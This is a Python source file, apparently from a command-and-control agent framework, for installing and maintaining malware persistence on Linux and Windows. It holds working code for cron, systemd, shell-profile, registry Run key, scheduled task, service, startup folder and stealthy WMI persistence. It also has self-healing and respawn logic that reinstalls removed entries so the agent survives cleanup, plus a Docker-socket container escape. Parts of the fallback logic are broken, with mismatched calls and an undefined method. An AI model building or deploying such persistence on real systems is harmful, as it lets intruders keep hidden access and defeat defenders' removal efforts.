"""
Persistence Manager — Self-healing persistence with signed manifest,
multi-vector installation (Linux/Windows), container awareness, and rollback.
"""
import asyncio
import base64
import hashlib
import json
import os
import platform
import shutil
import subprocess
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Dict, List, Optional, Set

from ._shared import run_cmd, ps_script, ps_escape, ok, fail


# ==================== DATA MODELS ====================

@dataclass
class PersistenceEntry:
    """Single persistence mechanism entry."""
    id: str
    vector: str                    # "systemd_user", "cron", "bashrc", "wmi", "run_key", "scheduled_task", "service", "startup_folder"
    platform: str                  # "linux", "windows"
    command: str                   # Command that achieves persistence
    args: Dict[str, Any] = field(default_factory=dict)  # Vector-specific args
    installed: bool = False
    installed_at: float = 0
    last_verified: float = 0
    verify_count: int = 0
    fail_count: int = 0
    metadata: Dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "id": self.id,
            "vector": self.vector,
            "platform": self.platform,
            "command": self.command,
            "args": self.args,
            "installed": self.installed,
            "installed_at": self.installed_at,
            "last_verified": self.last_verified,
            "verify_count": self.verify_count,
            "fail_count": self.fail_count,
            "metadata": self.metadata,
        }

    @classmethod
    def from_dict(cls, data: Dict[str, Any]) -> "PersistenceEntry":
        return cls(**data)


@dataclass
class PersistenceManifest:
    """Signed manifest of all persistence entries."""
    version: int = 1
    agent_id: str = ""
    created: float = field(default_factory=time.time)
    updated: float = field(default_factory=time.time)
    entries: Dict[str, PersistenceEntry] = field(default_factory=dict)
    signature: str = ""  # Ed25519 signature of canonical JSON

    def to_canonical_json(self) -> bytes:
        """Canonical JSON for signing (excludes signature field)."""
        data = {
            "version": self.version,
            "agent_id": self.agent_id,
            "created": self.created,
            "updated": self.updated,
            "entries": {eid: e.to_dict() for eid, e in self.entries.items()},
        }
        return json.dumps(data, separators=(",", ":"), sort_keys=True).encode()

    def to_dict(self) -> Dict[str, Any]:
        return {
            "version": self.version,
            "agent_id": self.agent_id,
            "created": self.created,
            "updated": self.updated,
            "entries": {eid: e.to_dict() for eid, e in self.entries.items()},
            "signature": self.signature,
        }

    @classmethod
    def from_dict(cls, data: Dict[str, Any]) -> "PersistenceManifest":
        manifest = cls(
            version=data.get("version", 1),
            agent_id=data.get("agent_id", ""),
            created=data.get("created", 0),
            updated=data.get("updated", 0),
        )
        manifest.signature = data.get("signature", "")
        manifest.entries = {eid: PersistenceEntry.from_dict(e) for eid, e in data.get("entries", {}).items()}
        return manifest


# ==================== SIGNING / VERIFICATION ====================

class ManifestSigner:
    """Ed25519 signing/verification for persistence manifests."""

    def __init__(self, private_key_b64: str = None, public_key_b64: str = None):
        self._private_key = None
        self._public_key = None
        if private_key_b64:
            self._load_private(private_key_b64)
        if public_key_b64:
            self._load_public(public_key_b64)

    def _load_private(self, b64: str):
        from cryptography.hazmat.primitives.asymmetric import ed25519
        priv_bytes = base64.b64decode(b64)
        if len(priv_bytes) != 32:
            raise ValueError("Ed25519 private key must be 32 bytes")
        self._private_key = ed25519.Ed25519PrivateKey.from_private_bytes(priv_bytes)
        self._public_key = self._private_key.public_key()

    def _load_public(self, b64: str):
        from cryptography.hazmat.primitives.asymmetric import ed25519
        pub_bytes = base64.b64decode(b64)
        if len(pub_bytes) != 32:
            raise ValueError("Ed25519 public key must be 32 bytes")
        self._public_key = ed25519.Ed25519PublicKey.from_public_bytes(pub_bytes)

    def sign(self, manifest: PersistenceManifest) -> str:
        if not self._private_key:
            raise ValueError("No private key loaded")
        canonical = manifest.to_canonical_json()
        signature = self._private_key.sign(canonical)
        return base64.b64encode(signature).decode()

    def verify(self, manifest: PersistenceManifest) -> bool:
        if not self._public_key or not manifest.signature:
            return False
        try:
            canonical = manifest.to_canonical_json()
            signature = base64.b64decode(manifest.signature)
            self._public_key.verify(signature, canonical)
            return True
        except Exception:
            return False


# ==================== PERSISTENCE VECTORS ====================

class PersistenceVectors:
    """Platform-specific persistence implementation."""

    # ----- LINUX VECTORS -----

    @staticmethod
    async def linux_systemd_user(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """systemd --user service with linger."""
        try:
            service_name = entry.args.get("service_name", "c2-agent.service")
            user_service_dir = Path.home() / ".config" / "systemd" / "user"
            user_service_dir.mkdir(parents=True, exist_ok=True)

            service_content = f"""[Unit]
Description={entry.args.get("description", "C2 Agent")}
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart={agent_path}
Restart=always
RestartSec=30
Environment=PATH=/usr/bin:/bin

[Install]
WantedBy=default.target
"""
            service_path = user_service_dir / service_name
            service_path.write_text(service_content)

            # Enable linger
            user = os.getenv("USER", "")
            if user:
                await run_cmd(["loginctl", "enable-linger", user], check=False)

            await run_cmd(["systemctl", "--user", "daemon-reload"], check=False)
            await run_cmd(["systemctl", "--user", "enable", service_name], check=False)
            await run_cmd(["systemctl", "--user", "start", service_name], check=False)

            return {"success": True, "vector": "systemd_user", "service": service_name}
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    async def linux_cron(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """Cron @reboot entry."""
        try:
            cron_line = f"@reboot {agent_path} >/dev/null 2>&1\n"
            # Read existing crontab
            result = await run_cmd(["crontab", "-l"])
            existing = result["stdout"] if result["ok"] else ""

            # Add if not present
            if cron_line.strip() not in existing:
                new_cron = existing.rstrip() + "\n" + cron_line
                proc = await asyncio.create_subprocess_exec(
                    "crontab", "-",
                    stdin=asyncio.subprocess.PIPE,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                )
                await proc.communicate(input=new_cron.encode())

            return {"success": True, "vector": "cron", "line": cron_line.strip()}
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    async def linux_bashrc(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """~/.bashrc append with marker."""
        try:
            bashrc = Path.home() / ".bashrc"
            marker = entry.args.get("marker", "# C2_PERSIST")
            line = f"{marker}\n{agent_path} >/dev/null 2>&1 &\n"

            if bashrc.exists():
                content = bashrc.read_text()
                if marker in content:
                    return {"success": True, "vector": "bashrc", "note": "Already present"}
                content += "\n" + line
            else:
                content = line

            bashrc.write_text(content)
            return {"success": True, "vector": "bashrc"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    async def linux_profile(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """~/.profile append."""
        try:
            profile = Path.home() / ".profile"
            marker = entry.args.get("marker", "# C2_PERSIST")
            line = f"{marker}\n{agent_path} >/dev/null 2>&1 &\n"

            if profile.exists():
                content = profile.read_text()
                if marker in content:
                    return {"success": True, "vector": "profile", "note": "Already present"}
                content += "\n" + line
            else:
                content = line

            profile.write_text(content)
            return {"success": True, "vector": "profile"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    # ----- WINDOWS VECTORS -----

    @staticmethod
    async def windows_run_key(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """HKCU\\Run registry key."""
        try:
            value_name = entry.args.get("value_name", "C2Agent")
            ps = f"""
$path = '{ps_escape(agent_path)}'
$name = '{ps_escape(entry.args.get("value_name", "C2Agent"))}'
Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name $name -Value $path -Force
"""
            result = await run_cmd(ps_script(ps))
            return {"success": result["ok"], "vector": "run_key", "value_name": value_name}
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    async def windows_scheduled_task(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """Scheduled Task (at logon)."""
        try:
            task_name = entry.args.get("task_name", "C2Agent")
            ps = f"""
$action = New-ScheduledTaskAction -Execute '{ps_escape(agent_path)}'
$trigger = New-ScheduledTaskTrigger -AtLogOn
$principal = New-ScheduledTaskPrincipal -UserId (whoami) -LogonType Interactive -RunLevel Highest
Register-ScheduledTask -TaskName '{ps_escape(task_name)}' -Action $action -Trigger $trigger -Principal $principal -Force
"""
            result = await run_cmd(ps_script(ps))
            return {"success": result["ok"], "vector": "scheduled_task", "task_name": task_name}
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    async def windows_service(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """Windows Service (requires admin)."""
        try:
            svc_name = entry.args.get("service_name", "C2Agent")
            ps = f"""
$svcName = '{ps_escape(svc_name)}'
$binPath = '{ps_escape(agent_path)}'
New-Service -Name $svcName -BinaryPathName $binPath -DisplayName 'C2 Agent' -StartupType Automatic -Description 'C2 Agent Service'
Start-Service $svcName
"""
            result = await run_cmd(ps_script(ps))
            return {"success": result["ok"], "vector": "service", "service_name": svc_name}
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    async def windows_startup_folder(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """Startup folder shortcut."""
        try:
            shortcut_name = entry.args.get("shortcut_name", "C2Agent.lnk")
            ps = f"""
$ws = New-Object -ComObject WScript.Shell
$shortcut = $ws.CreateShortcut("$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\{ps_escape(shortcut_name)}")
$shortcut.TargetPath = '{ps_escape(agent_path)}'
$shortcut.Save()
"""
            result = await run_cmd(ps_script(ps))
            return {"success": result["ok"], "vector": "startup_folder", "shortcut": shortcut_name}
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    async def windows_wmi(entry: PersistenceEntry, agent_path: str) -> Dict[str, Any]:
        """WMI Event Subscription (persistent, stealthy)."""
        try:
            consumer_name = entry.args.get("consumer_name", "C2AgentConsumer")
            filter_name = entry.args.get("filter_name", "C2AgentFilter")
            ps = f'''
$action = New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property @{{
    Name = '{ps_escape(consumer_name)}';
    CommandLineTemplate = '{ps_escape(agent_path)}';
    RunInteractively = $false;
}}
$trigger = New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property @{{
    Name = '{ps_escape(filter_name)}';
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Minute = 0";
    QueryLanguage = 'WQL';
}}
New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property @{{
    Filter = $trigger;
    Consumer = $action;
}}
'''
            result = await run_cmd(ps_script(ps))
            return {"success": result["ok"], "vector": "wmi", "consumer": consumer_name}
        except Exception as e:
            return {"success": False, "error": str(e)}


# ==================== CONTAINER DETECTION ====================

class ContainerDetector:
    """Detects if running inside container and escape vectors."""

    @staticmethod
    async def detect() -> Dict[str, Any]:
        result = {
            "in_container": False,
            "container_type": "none",
            "escape_vectors": [],
            "details": {},
        }

        # Check /proc/1/cgroup
        try:
            cgroup = Path("/proc/1/cgroup").read_text()
            if "docker" in cgroup:
                result["in_container"] = True
                result["container_type"] = "docker"
                result["details"]["cgroup"] = cgroup[:200]
            elif "containerd" in cgroup or "kubepods" in cgroup:
                result["in_container"] = True
                result["container_type"] = "containerd/k8s"
                result["details"]["cgroup"] = cgroup[:200]
        except Exception:
            pass

        # Check /.dockerenv
        if Path("/.dockerenv").exists():
            result["in_container"] = True
            result["container_type"] = "docker"

        # Check capabilities
        try:
            caps = Path("/proc/self/status").read_text()
            if "cap_sys_admin" in caps.lower():
                result["escape_vectors"].append("cap_sys_admin")
            if "cap_dac_override" in caps.lower():
                result["escape_vectors"].append("cap_dac_override")
        except Exception:
            pass

        # Check Docker socket
        if Path("/var/run/docker.sock").exists():
            result["escape_vectors"].append("docker_socket")

        # Check host PID namespace
        try:
            with open("/proc/1/stat", "r") as f:
                stat = f.read()
            if "systemd" not in stat.lower() and "init" not in stat.lower():
                result["details"]["pid1_not_init"] = True
        except Exception:
            pass

        return result

    @staticmethod
    async def try_docker_escape() -> Dict[str, Any]:
        """Attempt Docker socket escape (mount host /)."""
        if not Path("/var/run/docker.sock").exists():
            return {"success": False, "error": "Docker socket not accessible"}

        try:
            result = await run_cmd([
                "docker", "run", "--rm", "-v", "/:/host", "alpine",
                "chroot", "/host", "sh", "-c", "echo ESCAPED"
            ], timeout=15)
            return {"success": result["ok"], "output": result["stdout"]}
        except Exception as e:
            return {"success": False, "error": str(e)}


# ==================== PERSISTENCE MANAGER ====================

class PersistenceManager:
    """
    High-level persistence manager with self-healing, signed manifest,
    and cross-platform vector support.

    Usage:
        mgr = PersistenceManager(
            agent_id="agent-1",
            agent_path="/path/to/agent",
            crypto_key=agent.crypto.session_key,  # for manifest encryption
            signing_key_b64="...",  # Ed25519 private key for signing
            verify_key_b64="...",   # Ed25519 public key for verification
        )

        # Install multiple vectors
        await mgr.install_all(["systemd_user", "cron", "bashrc"])

        # Self-healing check (run periodically from beacon)
        report = await mgr.verify_and_heal()

        # Remove all (clean uninstall)
        await mgr.remove_all()
    """

    def __init__(
        self,
        agent_id: str,
        agent_path: str,
        crypto_key: bytes,           # 32 bytes for manifest encryption
        signing_key_b64: str = None,  # Ed25519 private key (builder)
        verify_key_b64: str = None,   # Ed25519 public key (agent)
    ):
        self.agent_id = agent_id
        self.agent_path = Path(agent_path).resolve()
        self.crypto_key = crypto_key
        self.manifest = PersistenceManifest(agent_id=agent_id)
        self.manifest_path = Path.home() / ".local" / "share" / "c2" / f".persist_manifest_{agent_id}.enc"
        self.signer = ManifestSigner(
            private_key_b64=signing_key_b64,
            public_key_b64=verify_key_b64,
        )
        self.vectors = PersistenceVectors()
        self.container_info: Dict[str, Any] = {}
        self._heal_task: Optional[asyncio.Task] = None
        self._respawn_threshold: int = 3  # after 3 failures, spawn fallback
        self._fallback_vectors: List[str] = []  # track respawned entries

    # ----- MANIFEST HANDLING -----

    def _load_manifest(self) -> bool:
        if self.manifest_path.exists():
            try:
                data = self.manifest_path.read_bytes()
                nonce = data[:12]
                tag = data[12:28]
                ciphertext = data[28:]
                from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
                cipher = Cipher(algorithms.AES(self.crypto_key), modes.GCM(nonce, tag))
                decryptor = cipher.decryptor()
                plaintext = decryptor.update(ciphertext) + decryptor.finalize()
                saved = json.loads(plaintext.decode())
                self.manifest = PersistenceManifest.from_dict(saved)

                # Verify signature if verify key available
                if self.signer._public_key and not self.signer.verify(self.manifest):
                    print("[persist] WARNING: Manifest signature verification FAILED")
                    return False
                return True
            except Exception as e:
                print(f"[persist] Failed to load manifest: {e}")
        return False

    def _save_manifest(self):
        self.manifest.updated = time.time()
        if self.signer._private_key:
            self.manifest.signature = self.signer.sign(self.manifest)

        plaintext = json.dumps(self.manifest.to_dict()).encode()
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        import secrets
        nonce = secrets.token_bytes(12)
        cipher = Cipher(algorithms.AES(self.crypto_key), modes.GCM(nonce))
        encryptor = cipher.encryptor()
        ciphertext = encryptor.update(plaintext) + encryptor.finalize()
        data = nonce + encryptor.tag + ciphertext
        self.manifest_path.write_bytes(data)

    # ----- VECTOR INSTALLATION -----

    VECTOR_MAP = {
        "systemd_user": (PersistenceVectors.linux_systemd_user, "linux"),
        "cron": (PersistenceVectors.linux_cron, "linux"),
        "bashrc": (PersistenceVectors.linux_bashrc, "linux"),
        "profile": (PersistenceVectors.linux_profile, "linux"),
        "run_key": (PersistenceVectors.windows_run_key, "windows"),
        "scheduled_task": (PersistenceVectors.windows_scheduled_task, "windows"),
        "service": (PersistenceVectors.windows_service, "windows"),
        "startup_folder": (PersistenceVectors.windows_startup_folder, "windows"),
        "wmi": (PersistenceVectors.windows_wmi, "windows"),
    }

    async def install_vector(self, vector: str, args: Dict[str, Any] = None) -> Dict[str, Any]:
        """Install a single persistence vector."""
        if vector not in self.VECTOR_MAP:
            return {"success": False, "error": f"Unknown vector: {vector}"}

        func, platform_required = self.VECTOR_MAP[vector]
        current_platform = platform.system().lower()
        if current_platform != platform_required:
            return {"success": False, "error": f"Vector {vector} requires {platform_required}, current is {current_platform}"}

        entry = PersistenceEntry(
            id=hashlib.sha256(f"{vector}:{time.time()}".encode()).hexdigest()[:16],
            vector=vector,
            platform=current_platform,
            command=str(self.agent_path),
            args=args or {},
        )

        result = await func(entry, str(self.agent_path))
        if result.get("success"):
            entry.installed = True
            entry.installed_at = time.time()
            entry.last_verified = time.time()
            self.manifest.entries[entry.id] = entry
            self._save_manifest()
            return {"success": True, "entry_id": entry.id, **result}
        return result

    async def install_all(self, vectors: List[str], args_map: Dict[str, Dict] = None) -> Dict[str, Any]:
        """Install multiple vectors (best effort, continues on failure)."""
        args_map = args_map or {}
        results = {}
        for vector in vectors:
            args = args_map.get(vector, {})
            results[vector] = await self.install_vector(vector, args)
            await asyncio.sleep(0.5)  # Small delay between installs
        return {"results": results, "installed": sum(1 for r in results.values() if r.get("success"))}

    # ----- VERIFICATION & SELF-HEALING -----

    async def verify_vector(self, entry_id: str) -> bool:
        """Verify a single persistence entry is still active."""
        entry = self.manifest.entries.get(entry_id)
        if not entry or not entry.installed:
            return False

        try:
            if entry.vector == "systemd_user":
                svc_name = entry.args.get("service_name", "c2-agent.service")
                result = await run_cmd(["systemctl", "--user", "is-active", svc_name])
                return result["ok"] and result["stdout"].strip() == "active"

            elif entry.vector == "cron":
                result = await run_cmd(["crontab", "-l"])
                if result["ok"]:
                    marker = entry.args.get("marker", "@reboot")
                    return marker in result["stdout"]
                return False

            elif entry.vector == "bashrc":
                bashrc = Path.home() / ".bashrc"
                marker = entry.args.get("marker", "# C2_PERSIST")
                if bashrc.exists():
                    return marker in bashrc.read_text()
                return False

            elif entry.vector == "run_key":
                value_name = entry.args.get("value_name", "C2Agent")
                ps = f"(Get-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name '{value_name}' -ErrorAction SilentlyContinue).{value_name}"
                result = await run_cmd(ps_script(ps))
                return result["ok"] and str(self.agent_path) in result["stdout"]

            elif entry.vector == "scheduled_task":
                task_name = entry.args.get("task_name", "C2Agent")
                ps = f"(Get-ScheduledTask -TaskName '{task_name}' -ErrorAction SilentlyContinue).State"
                result = await run_cmd(ps_script(ps))
                return result["ok"] and "Ready" in result["stdout"]

            elif entry.vector == "wmi":
                consumer = entry.args.get("consumer_name", "C2AgentConsumer")
                ps = f"(Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Filter \"Name='{consumer}'\" -ErrorAction SilentlyContinue).Name"
                result = await run_cmd(ps_script(ps))
                return result["ok"] and consumer in result["stdout"]

        except Exception:
            pass
        return False

    async def verify_all(self) -> Dict[str, bool]:
        """Verify all installed entries."""
        results = {}
        for entry_id, entry in self.manifest.entries.items():
            if entry.installed:
                results[entry_id] = await self.verify_vector(entry_id)
                entry.last_verified = time.time()
                entry.verify_count += 1
                if not results[entry_id]:
                    entry.fail_count += 1
        self._save_manifest()
        return results

    async def heal_vector(self, entry_id: str) -> Dict[str, Any]:
        """Reinstall a failed vector."""
        entry = self.manifest.entries.get(entry_id)
        if not entry:
            return {"success": False, "error": "Entry not found"}

        func, _ = self.VECTOR_MAP.get(entry.vector, (None, None))
        if not func:
            return {"success": False, "error": f"Unknown vector: {entry.vector}"}

        result = await func(entry, str(self.agent_path))
        if result.get("success"):
            entry.fail_count = 0
            entry.last_verified = time.time()
            entry.installed = True
        else:
            entry.fail_count += 1
        self._save_manifest()
        return result

    async def verify_and_heal(self) -> Dict[str, Any]:
        """Verify all vectors and heal failed ones (self-healing)."""
        verification = await self.verify_all()
        healed = []
        for entry_id, ok in verification.items():
            if not ok:
                result = await self.heal_vector(entry_id)
                if result.get("success"):
                    healed.append(entry_id)

        # MULTI-RESPAWN: if any healed entry still has few remaining fallback vectors,
        # proactively install on additional vectors so the agent can survive multiple removals
        respawned = []
        for entry_id in healed:
            entry = self.manifest.entries[entry_id]
            if entry.fail_count >= self._respawn_threshold:
                fallback = await self._install_fallback(entry_id)
                if fallback:
                    respawned.append(fallback)

        return {
            "verified": len(verification),
            "healthy": sum(1 for v in verification.values() if v),
            "healed": healed,
            "respawned": respawned,
        }

    async def _install_fallback(self, survived_entry_id: str) -> str | None:
        """Install on a different available vector (multi-respawn)."""
        survived = self.manifest.entries.get(survived_entry_id)
        if not survived:
            return None

        available = []
        for vname, (func, _) in self.VECTOR_MAP.items():
            # skip if same vector type or already installed
            already = any(e.vector == vname for e in self.manifest.entries.values())
            if not already:
                available.append((vname, func))

        if not available:
            return None

        # pick first available fallback
        vname, func = available[0]
        # include metadata so we know this is a respawn
        args = dict(survived.args)
        args["_respawn_of"] = survived_entry_id
        result = await func(None, str(self.agent_path), args)
        if result.get("success"):
            entry_id = self._register_entry(vname, args)
            return entry_id
        return None

    # ----- AUTO-HEAL BACKGROUND TASK -----

    def start_auto_heal(self, interval: int = 300):  # 5 minutes default
        """Start background self-healing task."""
        if self._heal_task:
            return

        async def heal_loop():
            while True:
                try:
                    await asyncio.sleep(interval)
                    await self.verify_and_heal()
                except asyncio.CancelledError:
                    break
                except Exception:
                    pass  # Log in production

        self._heal_task = asyncio.create_task(heal_loop())

    def stop_auto_heal(self):
        if self._heal_task:
            self._heal_task.cancel()
            self._heal_task = None

    # ----- REMOVAL -----

    async def remove_vector(self, entry_id: str) -> Dict[str, Any]:
        """Remove a single persistence vector."""
        entry = self.manifest.entries.get(entry_id)
        if not entry:
            return {"success": False, "error": "Entry not found"}

        try:
            if entry.vector == "systemd_user":
                svc_name = entry.args.get("service_name", "c2-agent.service")
                await run_cmd(["systemctl", "--user", "stop", svc_name], check=False)
                await run_cmd(["systemctl", "--user", "disable", svc_name], check=False)
                svc_path = Path.home() / ".config" / "systemd" / "user" / svc_name
                svc_path.unlink(missing_ok=True)

            elif entry.vector == "cron":
                result = await run_cmd(["crontab", "-l"])
                if result["ok"]:
                    lines = [l for l in result["stdout"].split("\n") if entry.args.get("marker", "@reboot") not in l]
                    proc = await asyncio.create_subprocess_exec(
                        "crontab", "-", stdin=asyncio.subprocess.PIPE
                    )
                    await proc.communicate(input="\n".join(lines).encode())

            elif entry.vector == "bashrc":
                bashrc = Path.home() / ".bashrc"
                marker = entry.args.get("marker", "# C2_PERSIST")
                if bashrc.exists():
                    content = bashrc.read_text()
                    bashrc.write_text("\n".join(l for l in content.split("\n") if marker not in l))

            elif entry.vector == "run_key":
                value_name = entry.args.get("value_name", "C2Agent")
                ps = f"Remove-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name '{value_name}' -ErrorAction SilentlyContinue"
                await run_cmd(ps_script(ps))

            elif entry.vector == "scheduled_task":
                task_name = entry.args.get("task_name", "C2Agent")
                ps = f"Unregister-ScheduledTask -TaskName '{task_name}' -Confirm:`$false -ErrorAction SilentlyContinue"
                await run_cmd(ps_script(ps))

            elif entry.vector == "wmi":
                consumer = entry.args.get("consumer_name", "C2AgentConsumer")
                filter_name = entry.args.get("filter_name", "C2AgentFilter")
                ps = f'''
Remove-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Filter "Filter = '{filter_name}'" -ErrorAction SilentlyContinue
Remove-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Query "Name = '{consumer}'" -ErrorAction SilentlyContinue
Remove-CimInstance -Namespace root/subscription -ClassName __EventFilter -Query "Name = '{filter_name}'" -ErrorAction SilentlyContinue
'''
                await run_cmd(ps_script(ps))

            del self.manifest.entries[entry_id]
            self._save_manifest()
            return {"success": True, "entry_id": entry_id}

        except Exception as e:
            return {"success": False, "error": str(e)}

    async def remove_all(self) -> Dict[str, Any]:
        """Remove all persistence vectors (clean uninstall)."""
        entry_ids = list(self.manifest.entries.keys())
        results = {}
        for entry_id in entry_ids:
            results[entry_id] = await self.remove_vector(entry_id)
            await asyncio.sleep(0.2)
        return {"results": results, "removed": sum(1 for r in results.values() if r.get("success"))}

    # ----- CONTAINER AWARENESS -----

    async def detect_container(self) -> Dict[str, Any]:
        self.container_info = await ContainerDetector.detect()
        return self.container_info

    async def try_container_escape(self) -> Dict[str, Any]:
        if not self.container_info.get("in_container"):
            return {"success": False, "error": "Not in container"}
        return await ContainerDetector.try_docker_escape()

    # ----- STATUS / EXPORT -----

    def get_status(self) -> Dict[str, Any]:
        return {
            "agent_id": self.agent_id,
            "manifest_version": self.manifest.version,
            "total_entries": len(self.manifest.entries),
            "installed": sum(1 for e in self.manifest.entries.values() if e.installed),
            "healthy": sum(1 for e in self.manifest.entries.values() if e.installed and e.fail_count == 0),
            "container": self.container_info,
            "entries": {eid: e.to_dict() for eid, e in self.manifest.entries.items()},
        }

    def export_manifest(self, path: str, include_signature: bool = True) -> bool:
        """Export manifest for backup/forensics."""
        try:
            data = self.manifest.to_dict()
            if not include_signature:
                data["signature"] = ""
            Path(path).write_text(json.dumps(data, indent=2))
            return True
        except Exception:
            return False


# ==================== HIGH-LEVEL HELPER ====================

async def persistence_install(
    vectors: List[str],
    agent_path: str,
    agent_id: str,
    crypto_key: bytes,
) -> Dict[str, Any]:
    """One-liner persistence installation."""
    mgr = PersistenceManager(
        agent_id=agent_id,
        agent_path=agent_path,
        crypto_key=crypto_key,
    )
    return await mgr.install_all(vectors)